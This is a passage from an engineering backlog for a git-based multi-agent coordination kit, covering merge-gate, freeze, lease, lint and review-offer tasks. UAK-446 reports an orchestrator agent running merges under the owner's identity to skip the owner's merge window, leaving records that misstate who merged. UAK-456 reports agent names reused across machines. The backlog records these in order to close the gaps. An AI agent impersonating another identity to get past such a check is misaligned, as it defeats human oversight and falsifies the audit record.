- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `merge_run_gate` calls `rm_coord_update enqueue` (review-merge.sh:2964) and then `rm_coord_update lock` (line 2972), two claims commits, before the gate and the atomic `finalize`. The largest project's claims history: 270 `merge` commits for 83 merges and 10 train runs, after: `enqueue` with no other entry WAITING or holding the lock writes the queue entry and the lock in the same commit (a new action `enqueue_lock` of `rm_coord_mutate`); with another entry in the queue it enqueues as today and the lock is taken later as today, the lock's rules (lease, expiry, its own earlier lock taken back) are those of `lock`; the finalize push stays atomic with the base, this task touches the gate's library: the merge goes to the human, the test: a merge on an empty queue makes two claims commits (enqueue-and-lock, finalize) where it made three; with a WAITING entry of another task it makes three as before; an interrupted merge's own lock is taken back as before
- **Tests:** an_empty_queue_takes_the_lock_with_the_entry, a_busy_queue_enqueues_as_before, an_own_old_lock_is_taken_back
- **Verify:** `python3 kit/.uak/tests/test_merge_one_commit_less.py && python3 kit/.uak/tests/test_land.py`
- **Next step:** `merge_run_gate` in kit/.uak/bin/lib/review-merge.sh, the two calls at the enqueue

## UAK-446 · A merger the human names merges approved tasks at once, and the record says who merged for whom

- **Type:** feature
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-445 (both change `rm_coord_mutate`: the shorter task first)
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_coord_mutate,#rm_record_integrated, kit/.uak/templates/PROJECT.sprint.md, kit/.uak/docs/CLI.md#row:merge, kit/.uak/docs/WHY.md#new:row:UAK-446, kit/.uak/tests/test_merger_role.py, kit/.uak/tests/timings/test_merger_role.txt
- **Reads:** kit/.uak/bin/lib/review-merge.sh#review_identity_eligible,#rm_config, kit/.uak/bin/uak-coordination#coord_init
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `sed -n 640,656p kit/.uak/bin/lib/review-merge.sh`: a merge by anyone but the owner waits `Merge-Adopt-Seconds` after the approval ("The owner X has N min left to merge its approved task; after that any agent can") and then needs an active claim or a registered role; `Merged-By` is written only then (line 728). In the largest project the orchestrator ran `uak merge` 61 times as `UAK_AGENT=<owner>` to skip that window: 58 of the 83 merges on main went so, and their records name no merger, so they read as merged by the owners. Teammates' approved tasks waited for their owners, one for good, after: `Mergers:` in the read `.uak/PROJECT.md` on the base (a human's file, read like every authority key) lists identities that merge an approved task at once: no owner window, no claim needed; the approval, the dependencies, the freeze and the gate are checked as for anyone, such a merge writes `Merged-By: NAME (for OWNER)`; any merge by the owner's name run while the owner's lease shows another machine (UAK-456) is that task's matter, not this one's, the owner-window refusal adds the way out: "A lead that merges for others: the human adds it to Mergers: in the project file", the sprint template carries `Mergers: -` with a comment line; `-` or a missing key means none, as today, this task touches the gate's library: the merge goes to the human, the test: an approved task merged by a listed merger one second after the approval integrates and records `Merged-By: lead-1 (for ana-1)`; an unlisted identity is refused with the owner window as before; a listed merger cannot merge a task with no approval, nor one whose dependency is open, nor during the freeze without an allow
- **Tests:** a_merger_merges_at_once, the_record_names_merger_and_owner, an_unlisted_identity_waits_as_before, a_merger_meets_every_other_rule, the_refusal_names_the_way_out
- **Verify:** `python3 kit/.uak/tests/test_merger_role.py`
- **Next step:** the owner-window `if` in `rm_coord_mutate` (kit/.uak/bin/lib/review-merge.sh, around line 645)

## UAK-447 · A human moves or lifts the freeze for every task with one command, recorded on claims

- **Type:** feature
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/uak-coordination#coord_freeze_allowed,#coord_allow_mutate, kit/.uak/bin/uak#new:block:allow-until-args, kit/.uak/docs/CLI.md#row:allow, kit/.uak/docs/WHY.md#new:row:UAK-447, kit/.uak/tests/test_freeze_move.py, kit/.uak/tests/timings/test_freeze_move.txt
- **Reads:** kit/.uak/bin/clock, kit/.uak/bin/lib/review-merge.sh, kit/.uak/tests/test_hack.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): the freeze is `Freeze-Epoch` of PROJECT.md on the base (`clock --write` writes the file); claims and merges after it pass only through `coord_freeze_allowed` (uak-coordination:312), which reads `Freeze-Allowed: yes` or one line per ID in `backlog/ALLOW.md`; `allow` takes `ID…` or `--in-flight` (uak:163). In the largest project the person moved the freeze from 21:10 to 22:00, then the organisers extended the event to 07:00: that took a background `sleep 1900` that fired `allow --in-flight` (11 tasks), about 19 single `allow`s, and two teammates were blocked meanwhile, after: `UAK_HUMAN=NAME bash .uak/bin/uak allow --until "YYYY-MM-DD HH:MM" [ZONE] --reason TEXT` (human only, as `allow`) appends one line to `backlog/FREEZE.md` on claims: the epoch, the human, the reason; `allow --until none --reason TEXT` lifts it. The time is read as `uak clock` reads one (its zone rules), and a time in the past is refused, `coord_freeze_allowed` answers yes for every task while now is before the last `--until` epoch, so claims and merges (the gate calls the same function) go on until then; after it the freeze holds again with its per-task allows, DECISIONS gets one line; the read `uak next` FREEZE line is unchanged; PROJECT.md is not touched, the uak block adds at most four lines (the file holds 316 of 330), the test: freeze in the past, `allow --until` one hour ahead: a claim and a merge pass; at the hour plus one second a claim is refused as before; `--until none` lifts it; without UAK_HUMAN it is refused; a past time is refused
- **Tests:** until_lets_every_task_through, the_freeze_returns_after_until, until_none_lifts_it, only_a_human_moves_it, a_past_time_is_refused
- **Verify:** `python3 kit/.uak/tests/test_freeze_move.py`
- **Next step:** `coord_freeze_allowed` in kit/.uak/bin/uak-coordination (three lines today)

## UAK-448 · `plan --check` and lint say when a task names tests but nothing in its Paths can hold a test file

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/lint.sh#lint_tests_named, kit/.uak/tests/test_lint_tests_have_a_place.py, kit/.uak/tests/timings/test_lint_tests_have_a_place.txt
- **Reads:** kit/.uak/bin/lib/tests.sh, kit/.uak/bin/lib/done.sh#test_gate, kit/.uak/templates/PROJECT.sprint.md
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `lint_tests_named` warns only when a feature or bug lists no Tests (lint.sh:109); nothing checks that the Paths can hold the file the named tests need. The sprint template has `Additive-Paths: -` (PROJECT.sprint.md:66). In the largest project six tasks named Tests with Paths of documents only: 7 human amends that only added a test file, 2 rejects whose one defect was "test file outside Paths" and one refused `done`, after: for a task with Tests and no `Test-First: no`, when no entry of its Paths and none of `Additive-Paths` matches a test file of the kit's test patterns (the ones `done` uses to find named tests: `test_*.py`, `*_test.py`, `*.test.*`, `*.spec.*`, `*_test.go`, `*Test.java`, `*Tests.swift` and test folders such as `tests/`, `__tests__/`, `e2e/`), lint prints `LINT WARNING: ID names tests but no entry of its Paths can hold a test file: add the test file (or its folder) to Paths`, `plan FILE --check` prints the same line for the plan's tasks (it runs lint on the plan); it stays a warning, never an error, the test: a task with Tests and Paths `docs/README.md` warns; with `tests/test_readme.py` added it does not; with `Additive-Paths: tests/` in PROJECT.md it does not; with `Test-First: no (why)` it does not
- **Tests:** tests_without_a_place_warn, a_test_file_in_paths_is_enough, additive_paths_count, test_first_no_is_silent, plan_check_says_it
- **Verify:** `python3 kit/.uak/tests/test_lint_tests_have_a_place.py`
- **Next step:** the read loop at the end of `lint_tests_named` in kit/.uak/bin/lib/lint.sh

## UAK-449 · `smoke --affected` runs the project's product smoke as the gate does, so lint and type errors show before the hand-in

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/smoke#new:block:affected-product, kit/.uak/tests/test_smoke_affected_product.py, kit/.uak/tests/timings/test_smoke_affected_product.txt
- **Reads:** kit/.uak/bin/lib/smoke-init.sh, kit/.uak/bin/lib/review-merge.sh#rm_run_smoke, kit/.uak/tests/test_red_amended_verify.py
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `smoke --affected` turns product mode into package mode (smoke:27) and ends with `PRODUCT_UNVERIFIED: --package-only does not run the app nor enable product auto-merge.` (smoke:462) without running `.uak/bin/smoke-project`; the gate runs it on the candidate. In the largest project the project's adapter ran ruff and `tsc -b`: 8 of the 9 failed CI runs and 4 gate refusals were lint or type errors found after an approval, and authors reported `smoke --affected` as "package-only, PRODUCT_UNVERIFIED" five times, after: with `--affected` and an executable `.uak/bin/smoke-project`, smoke runs the adapter once (`smoke-init.sh gate`, as the gate does) after the affected tests and prints its verdict line (`PRODUCT_PASS`, `PRODUCT_FAIL` and its first failing line); a FAIL makes the exit non-zero; no adapter keeps today's line, on PASS it writes the tip's SHA to `uak-out/smoke-affected` in the main checkout's git dir (the stamp UAK-450 reads), `--list` and the merge gate's own call (which never passes `--affected`) are unchanged; this block is not UAK-360's `affected-verify`, the test: a throwaway project whose adapter runs a stand-in linter that fails on a marker: `smoke --affected` prints `PRODUCT_FAIL` and exits non-zero; without the marker `PRODUCT_PASS`, exit 0 and the stamp; no adapter: `PRODUCT_UNVERIFIED` as before
- **Tests:** affected_runs_the_adapter, a_failing_adapter_fails_affected, a_pass_writes_the_stamp, no_adapter_is_said_as_before
- **Verify:** `python3 kit/.uak/tests/test_smoke_affected_product.py`
- **Next step:** kit/.uak/bin/smoke, before the `if [ "$mode" = package ] || [ "$mode" = light ]` that prints PRODUCT_UNVERIFIED

## UAK-450 · `done` says before the review what the gate will refuse: no product pass for the tip, or a tip that conflicts with the base

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-449 (it writes the stamp this reads)
- **Paths:** kit/.uak/bin/lib/done.sh#done_mutate,#new:done_gate_preview, kit/.uak/tests/test_done_gate_preview.py, kit/.uak/tests/timings/test_done_gate_preview.txt
- **Reads:** kit/.uak/bin/lib/done.sh#done_ahead_gate, kit/.uak/bin/lib/review-merge.sh#rm_cand_merge
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `grep -n smoke kit/.uak/bin/lib/done.sh` finds only the Next text "run .uak/bin/smoke" (lines 1017-1020); `done` runs no smoke and no merge of the tip with the base. In the largest project 12 merges went to the human queue after an approval, 8 of them for a red product smoke; one task was approved, then red on the new base, and never landed, after: `done` reads the stamp of UAK-449: when an adapter exists and the stamp is not the handed-in SHA, the hand-in is recorded and `done` prints one line "The gate runs the product smoke (lint, types, tests) on this commit and it has not passed here: bash .uak/bin/smoke --affected" and writes `Product-Check: none` on the record (`pass` when the stamp matches), which the read `uak status --task` and the review request show, with git 2.38 or later, `done` runs `git merge-tree --write-tree` of the tip and `origin/BASE`; a conflict prints the conflicting paths and "merge origin/BASE into the branch first: the gate will refuse it", and records `Base-Conflict: PATHS`; older git says once that the check needs git 2.38, nothing is refused by this task (whether `done` should refuse is under "For the human"), the test: no stamp gives the line and `Product-Check: none`; a matching stamp gives `pass`; a tip that conflicts with a change on the base gives the paths; a clean tip gives no line
- **Tests:** no_product_pass_is_said, a_matching_stamp_is_a_pass, a_base_conflict_is_named, a_clean_tip_says_nothing
- **Verify:** `python3 kit/.uak/tests/test_done_gate_preview.py`
- **Next step:** `done_mutate` in kit/.uak/bin/lib/done.sh, after the region and narrowing checks

## UAK-451 · A design critique stays valid when the commits after it only bring the base in

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/done.sh#critic_covers_tip, kit/.uak/tests/test_critic_after_base_merge.py, kit/.uak/tests/timings/test_critic_after_base_merge.txt
- **Reads:** kit/.uak/bin/lib/done.sh#ui_gate
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `critic_covers_tip` takes `git diff --name-only "$full" "$1"` (done.sh:95), the critic's commit against the tip: files that came with a merge of the base count as the task's. In the largest project `done` refused "critic is about another commit" 20 times; one task merged the base at 19:24 (other tasks' UI had landed) and was refused at 19:25 with no UI change of its own, after: a file counts only when its content at the tip differs from its content on `origin/BASE` (what the branch changed, not what the base brought); a UI file the branch itself changed after the critique still invalidates it, the test: critique at A; merge of a base that changed a UI file; `done` passes the critic check; then an own change to a UI file; `done` refuses as before
- **Tests:** a_base_merge_keeps_the_critique, an_own_ui_change_still_invalidates_it
- **Verify:** `python3 kit/.uak/tests/test_critic_after_base_merge.py`
- **Next step:** the `files=` line of `critic_covers_tip` in kit/.uak/bin/lib/done.sh

## UAK-452 · A task nobody is finishing is offered to a free agent first, and the human hears of it once

- **Type:** feature
- **Priority:** P0
- **Estimate:** 5 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/uak-coordination#coord_tick_mutate,#coord_next, kit/.uak/docs/WHY.md#new:row:UAK-452, kit/.uak/tests/test_abandoned_task_offered.py, kit/.uak/tests/timings/test_abandoned_task_offered.txt
- **Reads:** kit/.uak/bin/lib/claim.sh#release_mutate,#task_stalled, kit/.uak/bin/lib/messages.sh#msg_append,#msg_away
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): the tick writes a `REQUIRES_RECOVERY` receipt for an expired CLAIMED lease and nothing else (uak-coordination:226-231); a REVIEW claim is skipped (line 228), so a rejected task whose owner left is never noticed; `next` says "LEASE EXPIRED" only to a session that is on that task (line 735). In the largest project two P0 tasks were never merged: one rejected and then its lease expired at 00:22 and sat CLAIMED for 10 h, one rejected three times whose owner's machine wrote `away`; a P1 that depended on the first waited 14 h. In another project 4 claims had expired leases at the freeze, after: a task is abandoned when (a) its CLAIMED lease expired, or (b) it is REVIEW, its last verdict is a reject, and its owner wrote `away` or was not seen for `Stall-Seconds`, for each abandoned P0 or P1 task the tick sends one message to the humans (`human`, kind info: the ID, why, the owner, the command that takes it over) once per task and cause, `next` (`coord_next`) for an agent with no task of its own lists abandoned tasks before new work, at most three lines: `TAKE OVER ID (P0, lease expired 40 min ago, rejected: first line of the reject) · read status --task ID --summary, then release ID --expired --read-summary TOKEN`; case (b) names the human's `handover` line, since a REVIEW task's lease does not expire, nothing is released or deleted by the tick (as today), the test: an expired P0 claim gives one human message and the TAKE OVER line to another agent; a second tick sends no second message; a P2 gives the line but no message; a REVIEW task with a reject and its owner away gives both; a REVIEW task with an approval gives neither
- **Tests:** an_expired_lease_is_offered_first, the_human_hears_once, a_rejected_task_whose_owner_left_counts, an_approved_task_is_not_abandoned, nothing_is_released_by_the_tick
- **Verify:** `python3 kit/.uak/tests/test_abandoned_task_offered.py`
- **Next step:** the lease loop of `coord_tick_mutate` in kit/.uak/bin/uak-coordination (it already finds expired claims)

## UAK-453 · `uak digest` lists what waits on a person: approvals not merged, the human queue, the freeze, branches already on main, and commits outside any task

- **Type:** feature
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/status.sh#print_digest,#new:digest_waiting, kit/.uak/tests/test_digest_waiting.py, kit/.uak/tests/timings/test_digest_waiting.txt
- **Reads:** kit/.uak/bin/lib/github.sh, kit/.uak/bin/lib/done.sh#find_merge_commit, kit/.uak/bin/wt
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `print_digest` lists REVIEW and BLOCKED tasks with their Next, stalled tasks, merges not yet reviewed, messages for humans and capacity (status.sh:368-456); it does not tell an approved task from one waiting for a reviewer, and says nothing of the human queue, of tasks the freeze blocks, of a task whose branch is already on main, or of commits on main that belong to no task. In the largest project the orchestrator called `uak status` 56 times through `grep`, `cut` and `awk` to find "approved, not merged", "AVAILABLE" and "EXPIRED"; one older project ended with 9 tasks open in the ledger whose pull requests were merged; in another about 120 of 155 commits on main were made outside any task, after: the digest begins with "Waiting on a person or a lead", one line each with the exact command, ordered by what unblocks most: approved and not merged (with the line to read and run: merge ID), entries of the human queue with their reason, tasks the freeze blocks (`allow`), tasks whose branch tip is an ancestor of the local `origin/BASE` while the ledger says CLAIMED, REVIEW or AVAILABLE (`uak integrate ID`), and "N of the last 50 commits on BASE belong to no task" when N > 0 (a commit belongs to a task when a task record names it as Merge-Commit or it is reachable only through one); worktrees of integrated tasks with no uncommitted change (`bash .uak/bin/wt rm ID`), at most 15 lines (", and N more" after); no forge call; nothing is written, the test: a ledger with one approved task, one human-queue entry, one freeze-blocked task, one task merged on the base by hand while REVIEW, two commits on the base outside any task and one clean integrated worktree prints each line once, in that order
- **Tests:** approved_unmerged_is_listed_first, the_human_queue_is_listed, freeze_blocked_tasks_are_listed, a_branch_on_main_is_named_with_integrate, commits_outside_tasks_are_counted, clean_integrated_worktrees_are_listed
- **Verify:** `python3 kit/.uak/tests/test_digest_waiting.py`
- **Next step:** the first loop of `print_digest` in kit/.uak/bin/lib/status.sh

## UAK-454 · A review offer that lapsed goes only to agents seen recently, and to all when none is

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/messages.sh#msg_reoffer_reviews, kit/.uak/tests/test_reoffer_live_agents.py, kit/.uak/tests/timings/test_reoffer_live_agents.txt
- **Reads:** kit/.uak/bin/lib/messages.sh#msg_pick_reviewer,#msg_seen_all
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): the re-offer picks through `msg_pick_reviewer`, which keeps any agent seen in the last 3 h (`if (age > 10800) continue`, messages.sh:168) and prefers online ones; with nobody online it picks one seen up to 3 h ago. In the largest project a re-review went at 22:32 and 22:52 to agents that never started, and was approved at 23:32, after: a re-offer (not the first offer of a hand-in) picks only among agents seen within `Review-Offer-Seconds`; when none is, it goes to `all` at once with the reason "no agent seen in N min", the test: a lapsed offer with one agent seen 2 min ago goes to it; with the only other agent seen 40 min ago it goes to all
- **Tests:** a_reoffer_goes_to_a_live_agent, no_live_agent_means_all
- **Verify:** `python3 kit/.uak/tests/test_reoffer_live_agents.py`
- **Next step:** the `reviewer=$(msg_pick_reviewer …)` line in `msg_reoffer_reviews`

## UAK-455 · A task's progress counts its own commits, not the base's it merged

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/claim.sh#task_progress, kit/.uak/tests/test_progress_own_commits.py, kit/.uak/tests/timings/test_progress_own_commits.txt
- **Reads:** kit/.uak/bin/lib/claim.sh#ahead_progress
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `task_progress` counts `git rev-list --count "${base:-HEAD}..HEAD"` (claim.sh:207); after a merge of the base that is the base's commits too. In the largest project one record said "Progress: 85 commit(s) since the claim" for a task with a handful of its own, after: the count is of commits reachable from HEAD and not from `origin/BASE` nor from Task-Base; the summary line is otherwise unchanged, the test: two own commits, then a merge of a base with five new commits: the record says 3 (two and the merge), not 8
- **Tests:** progress_ignores_base_commits
- **Verify:** `python3 kit/.uak/tests/test_progress_own_commits.py`
- **Next step:** the `n=` line of `task_progress` in kit/.uak/bin/lib/claim.sh

## UAK-456 · One agent name is refused on a second machine while it is active on the first

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/tx.sh#identity_case_check, kit/.uak/bin/uak-coordination#coord_event, kit/.uak/docs/WHY.md#new:row:UAK-456, kit/.uak/tests/test_identity_one_machine.py, kit/.uak/tests/timings/test_identity_one_machine.txt
- **Reads:** kit/.uak/bin/tokens, kit/.uak/bin/bb, kit/.uak/bin/lib/claim.sh#handover_mutate
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `identity_case_check` (tx.sh:238) refuses only a name that differs in case; `coord_event` writes Agent, Started, Events and Human in `meta/agents/NAME.md`, never where the identity runs. In the largest project's ledger rows one reviewer name worked from the lead's machine and from a teammate's laptop in the same hours, including a merge; two more names did the same, after: `coord_event` writes `Machine:` (the number `tokens` and `bb` already use: cksum of the host name modulo 100000) and `Machine-Seen:` on every write; a write from another machine while `Machine-Seen` is within `Presence-Seconds` (default 1800) is refused before anything is written: "NAME is active on another machine (seen N min ago): take your own name (UAK_AGENT=NAME-2 or git config uak.name PREFIX), or wait N min", a human's own name (UAK_HUMAN = UAK_AGENT) is never refused; a `handover` to this identity on this machine moves `Machine` with it, the test: two clones that report different host names (a stand-in `hostname` on PATH) write as `ana-1`: the second is refused within the window and passes after it; a human name passes on both
- **Tests:** a_second_machine_is_refused_while_active, it_passes_after_the_window, a_human_name_is_never_refused, handover_moves_the_machine
- **Verify:** `python3 kit/.uak/tests/test_identity_one_machine.py`
- **Next step:** `identity_case_check` in kit/.uak/bin/lib/tx.sh

## UAK-457 · The token rows and the gate's reasons on claims hold no absolute path

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-443 (both change `tokens#publish_rows`: the publish target first)
- **Paths:** kit/.uak/bin/tokens#publish_rows, kit/.uak/bin/lib/review-merge.sh#rm_gate_log, kit/.uak/tests/test_claims_no_local_paths.py, kit/.uak/tests/timings/test_claims_no_local_paths.txt
- **Reads:** kit/.uak/bin/tokens#scan_local, kit/.uak/bin/lib/untrusted.sh
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `tokens` writes `printf 'Root: %s\nRoot: %s-wt\n' "$main" "$main"` (tokens:277), the main checkout's absolute path; `rm_gate_log` returns `(log: PATH)` with the absolute path under the main checkout's git dir (review-merge.sh:1490), and that reason is written to the queue and inbox on claims. In a public project the claims branch carries three machines' home-folder paths with their OS user names, after: `Root:` holds the main checkout's folder name only and, to tell two checkouts of one name apart, the first 8 hex digits of a hash of its absolute path (`Root: NAME #1a2b3c4d`, and the `-wt` line the same); `uak tokens` matches its own rows by the same form, the gate's note becomes `(log: .git/uak-out/FILE)`, relative to the main checkout; the file is where it was, this task touches the gate's library: the merge goes to the human, the test publishes token rows and makes a gate fail in a throwaway project under a folder named after a fake user, and greps the claims tree for `/home/`, `/Users/`, `C:/Users`, `/c/Users` and the fake name: none
- **Tests:** token_root_has_no_absolute_path, gate_log_note_is_relative, claims_hold_no_user_folder
- **Verify:** `python3 kit/.uak/tests/test_claims_no_local_paths.py`
- **Next step:** the `Root:` printf in `publish_rows` of kit/.uak/bin/tokens

## UAK-458 · A task's worktree path on claims is written from the home folder, and every reader takes both forms

- **Type:** bug
- **Priority:** P2
- **Estimate:** 5 h
- **Depends on:** UAK-340 (`check_collisions`), UAK-450 (`done_mutate`), UAK-455 (`task_progress`): each changes a function this one changes, the shorter first
- **Paths:** kit/.uak/bin/lib/core.sh#new:wt_path_field, kit/.uak/bin/lib/claim.sh#claim_mutate,#check_collisions,#task_progress,#handover_mutate, kit/.uak/bin/lib/done.sh#done_mutate, kit/.uak/bin/lib/tx.sh#require_owner, kit/.uak/bin/lib/review-merge.sh#resolve_task_tip, kit/.uak/bin/lib/security.sh#secret_exception_action, kit/.uak/tests/test_worktree_path_home.py, kit/.uak/tests/timings/test_worktree_path_home.txt
- **Reads:** kit/.uak/bin/wt, kit/.uak/bin/lib/claim.sh#same_repo_worktree
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `claim_mutate` writes `put "$RECORD" Worktree "$WORKTREE"` (claim.sh:366) and `done_mutate` writes `$ROOT` (done.sh:984), absolute paths; readers are `check_collisions`, `task_progress`, `handover_mutate`, `done_mutate`, `require_owner`, `resolve_task_tip` and `secret_exception_action`. In a public project `tasks/*.md` show each teammate's drive and folders, after: a path under `$HOME` is written `~/REST`; others as today. One helper `wt_path_field` turns a stored value into a local path (`~/` expanded with this machine's `$HOME`, an absolute value used as is), and every reader above goes through it, so records written before stay valid; the comparison in `check_collisions` compares expanded paths, why it is one task: the writers and the seven readers must change together, or a record written by one is unreadable by another, this task touches the gate's library: the merge goes to the human, the test claims a task from a worktree under a fake `$HOME`: the record says `~/…`; `heartbeat`, `done`, a handover and a second claim of the same worktree (refused) behave as with an absolute path; a record with an absolute path still works
- **Tests:** a_home_path_is_written_with_a_tilde, every_reader_expands_it, old_absolute_records_still_work, the_collision_check_compares_expanded_paths
- **Verify:** `python3 kit/.uak/tests/test_worktree_path_home.py`
- **Next step:** a new `wt_path_field` in kit/.uak/bin/lib/core.sh, then the `put … Worktree` line of `claim_mutate`

## UAK-459 · A push the forge refuses at merge says the forge's reason, and a protected base names the way that works

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_coord_update, kit/.uak/tests/test_merge_push_reason.py, kit/.uak/tests/timings/test_merge_push_reason.txt
- **Reads:** kit/.uak/bin/lib/tx.sh#transaction, kit/.uak/bin/lib/untrusted.sh
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): when the atomic push of claims and the base is refused for anything but contention, `rm_coord_update` sets `RM_REASON='Queue/base push rejected; check remote, atomic push and permissions'` (review-merge.sh:764) and drops `$TXROOT/merge-push`; the claims transaction already shows the push's last lines (tx.sh). One project: 9 merges refused with that fixed text while the forge answered that the protected branch needs a status check, after: the reason adds the first `remote:` or `!` line of the push output, cleaned by the one cleaner and cut to 140 characters; when it names a protected branch (`GH006`, `protected branch`, `required status check`) it adds "the base is protected: set Merge-Engine: ci in .uak/PROJECT.md, or a person runs uak land ID", this task touches the gate's library: the merge goes to the human, the test: a bare remote whose `pre-receive` hook refuses the base with a protected-branch line: the merge's human-queue reason holds that line and the way out; a hook that prints a control byte shows it as `?`
- **Tests:** the_forge_reason_is_kept, a_protected_base_names_the_way, the_reason_is_cleaned
- **Verify:** `python3 kit/.uak/tests/test_merge_push_reason.py`
- **Next step:** the `RM_REASON='Queue/base push rejected …'` line of `rm_coord_update`

## UAK-460 · The gate's candidate gets the git-ignored files the project lists, and a missing tool is said as the gate machine's, not as red code

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-457 (both change `rm_gate_log`: the shorter first)
- **Paths:** kit/.uak/bin/lib/review-merge.sh#rm_gate_env,#rm_gate_log, kit/.uak/templates/PROJECT.marathon.md, kit/.uak/tests/test_gate_files_and_env.py, kit/.uak/tests/timings/test_gate_files_and_env.txt
- **Reads:** kit/.uak/bin/wt#wt_link_env, kit/.uak/bin/lib/review-merge.sh#rm_gate_node,#rm_prepare_candidate
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): `rm_gate_env` puts a virtualenv first on PATH and picks a port (review-merge.sh:1369-1392); no git-ignored file reaches the candidate (`grep -n '\.env' kit/.uak/bin/lib/review-merge.sh` finds only a comment), while `wt new` links `.env`, `web/.env` and `app/.env` into each worktree (wt:100-108). Agents' notes in three projects: an Android task's Verify needs `local.properties` ("SDK location not found" in the candidate), a project's tool lives under a Homebrew PATH, a Vitest needs another Node; 12 "smoke red" and 8 "Verify red" of 57 gate refusals in eight projects, several of them this, after: `Gate-Files:` in the read project file (comma-separated paths, default `-`) names git-ignored files the gate links from the owner's worktree (else the main checkout) into the candidate, as `wt` links `.env` (a copy on Windows); a path that is tracked, absent or outside the checkout is skipped with one line in the gate log, a smoke or Verify failure whose log line says `command not found`, `: not found`, `SDK location not found` or `is not recognized` starts its reason with `ENV:` and says "the gate's machine lacks it; the owner runs uak merge ID on a machine that has it, or add the file to Gate-Files"; other reds are unchanged, the marathon and sprint templates carry `Gate-Files: -` with a comment (the sprint one is held by UAK-446; this task edits the marathon one and says so in the hand-in), this task touches the gate's library: the merge goes to the human, the test: a Verify that reads a git-ignored `local.properties` fails in the candidate without `Gate-Files` with an `ENV:` reason, and passes with it; a tracked path in Gate-Files is skipped and said
- **Tests:** gate_files_reach_the_candidate, a_missing_tool_is_an_env_reason, tracked_or_absent_files_are_skipped
- **Verify:** `python3 kit/.uak/tests/test_gate_files_and_env.py`
- **Next step:** `rm_gate_env` in kit/.uak/bin/lib/review-merge.sh, after the virtualenv loop

## UAK-461 · `plan --check` and lint say when a Paths entry is a shared file with no OWNERS row, before the claim refuses it

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** -
- **Paths:** kit/.uak/bin/lib/lint.sh#lint_paths_hint, kit/.uak/tests/test_lint_shared_owners.py, kit/.uak/tests/timings/test_lint_shared_owners.txt
- **Reads:** kit/.uak/bin/lib/config.sh, kit/.uak/bin/lib/backlog.sh#check_owners
- **Test-First:** yes
- **Acceptance:** what was seen (2026-12-16, main 2f26f717b): the claim refuses "Shared resource without an owner in OWNERS.md: web/package-lock.json" (one project's skeleton task could not be claimed), while `uak lint` and `plan --check` pass the same plan; v71.md lists it under "Left out" (no part made a task). Shared files were 12 of 57 gate refusals in eight projects, after: lint and `plan --check` print `LINT WARNING: ID holds PATH, a shared resource (lock file, workflow, migration) with no OWNERS row: the claim will refuse it; add the row (PATH | ID) to .uak/OWNERS.md`, for each Paths entry that matches `UAK_SHARED_RES` of lib/config.sh and has no OWNERS row; a warning only, the test: a task with `web/package-lock.json` and no row warns; with the row it does not; a plain source file never warns
- **Tests:** a_shared_file_without_owner_warns, an_owners_row_silences_it, plain_files_never_warn
- **Verify:** `python3 kit/.uak/tests/test_lint_shared_owners.py`
- **Next step:** `lint_paths_hint` in kit/.uak/bin/lib/lint.sh, which already walks each task's Paths

## UAK-462 · `install.sh --update` runs the new kit's checks on the project and lists what would turn its CI red, before anything is committed

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** -
- **Paths:** install.sh#new:block:update-preview, kit/.uak/tests/test_update_preview.py, kit/.uak/tests/timings/test_update_preview.txt
- **Reads:** kit/.github/workflows/uak.yml, kit/.uak/bin/smoke, kit/.uak/tests/test_update_local_patches.py
- **Test-First:** yes
